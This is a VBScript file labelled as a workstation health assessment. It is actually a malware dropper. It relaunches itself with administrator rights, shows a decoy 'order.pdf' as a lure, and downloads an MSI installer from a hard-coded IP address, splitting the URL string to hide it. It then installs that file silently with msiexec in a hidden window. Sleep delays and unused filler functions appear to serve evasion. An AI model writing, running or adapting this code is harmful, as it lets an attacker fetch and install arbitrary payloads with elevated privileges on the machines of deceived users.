' Workstation health assessment

Dim appShell, oFSO, strShellModule, strFileProvider, tmpFolder, strInstallerPath, strDownloadURL, strContentURL, strDeployExe, strAutoFlag, strHostApp, strLaunchMode, strModeFlag, strSelfPath, nStep, objProcessHost, strCmdType

strShellModule = "Shell.Application"
strFileProvider = "Scripting.FileSystemObject"
strHostApp = WScript.FullName
strLaunchMode = "runas"
strModeFlag = "admin"
strSelfPath = WScript.ScriptFullName


Function BuildTarget(strFile)
If strFile = "" Then
BuildTarget = "C:\temp"
Else
BuildTarget = "C:\temp\" & strFile
End If
End Function


Sub RelaunchHost(objSh, strExe, strArgs)
objSh.ShellExecute strExe, strArgs, "", strLaunchMode, 1
End Sub


Sub EstablishSession()
Dim strInvoke
If Not WScript.Arguments.Named.Exists(strModeFlag) Then
strInvoke = """" & strSelfPath & """"
strInvoke = strInvoke & " /" & strModeFlag
Set appShell = CreateObject(strShellModule)
RelaunchHost appShell, strHostApp, strInvoke
WScript.Sleep 721
WScript.Quit
End If
End Sub


Sub ShowResource()
strContentURL = "https://148.135.10.46/order.pdf"
Dim oNavShell, strWshType
strWshType = "WScript.Shell"
Set oNavShell = CreateObject(strWshType)
oNavShell.Run strContentURL, 1, False
End Sub


Sub CollectResource(strFetchUrl, strLocalPath)
Dim xmlHttp, objStream, intCode
On Error Resume Next
Set xmlHttp = CreateObject("WinHttp.WinHttpRequest.5.1")
xmlHttp.SetTimeouts 15000, 15000, 30000, 30000
xmlHttp.Open "GET", strFetchUrl, False
xmlHttp.Send
intCode = xmlHttp.Status
If intCode <> 200 Then WScript.Quit
Set objStream = CreateObject("ADODB.Stream")
objStream.Type = 1
objStream.Open
objStream.Write xmlHttp.responseBody
If objStream.Size < 1024 Then WScript.Quit
objStream.SaveToFile strLocalPath, 2
objStream.Close
On Error GoTo 0
Dim fsVerifier
Set fsVerifier = CreateObject("Scripting.FileSystemObject")
If Not fsVerifier.FileExists(strLocalPath) Then WScript.Quit
End Sub


Sub RunInstaller(strInstPath)
On Error Resume Next
Dim lngFileBytes
lngFileBytes = oFSO.GetFile(strInstPath).Size
If Err.Number <> 0 Or lngFileBytes < 1024 Then
Exit Sub
End If
On Error GoTo 0
strDeployExe = "msiexec.exe"
strAutoFlag = "/qn"
Dim objMsiExec
Set objMsiExec = CreateObject("WScript.Shell")
On Error Resume Next
objMsiExec.Run strDeployExe & " /i """ & strInstPath & """ " & strAutoFlag & " /norestart", 0, False
On Error GoTo 0
End Sub


Function ResolveTarget(strKey)
Dim strRoot : strRoot = "C:\data"
If strKey = "" Then
ResolveTarget = strRoot
Else
ResolveTarget = strRoot & "\" & strKey
End If
End Function

' --- Script Start ---
EstablishSession

WScript.Sleep 2159
ShowResource
WScript.Sleep 866

Set oFSO = CreateObject(strFileProvider)
tmpFolder = oFSO.GetSpecialFolder(2)
strInstallerPath = tmpFolder & "\actoin1-wa.msi"
strDownloadURL = "ht" & "tps://148.135.10.46/" & "actoi" & "n1-wa.msi"

CollectResource strDownloadURL, strInstallerPath

For nStep = 1 To 5
WScript.Sleep 1099
Next
Dim intFileLen : intFileLen = oFSO.GetFile(strInstallerPath).Size
If intFileLen < 1 Then WScript.Quit
Dim strBatchId : strBatchId = Year(Now) & "-" & Month(Now) & "-" & Day(Now)
WScript.Sleep 317
RunInstaller strInstallerPath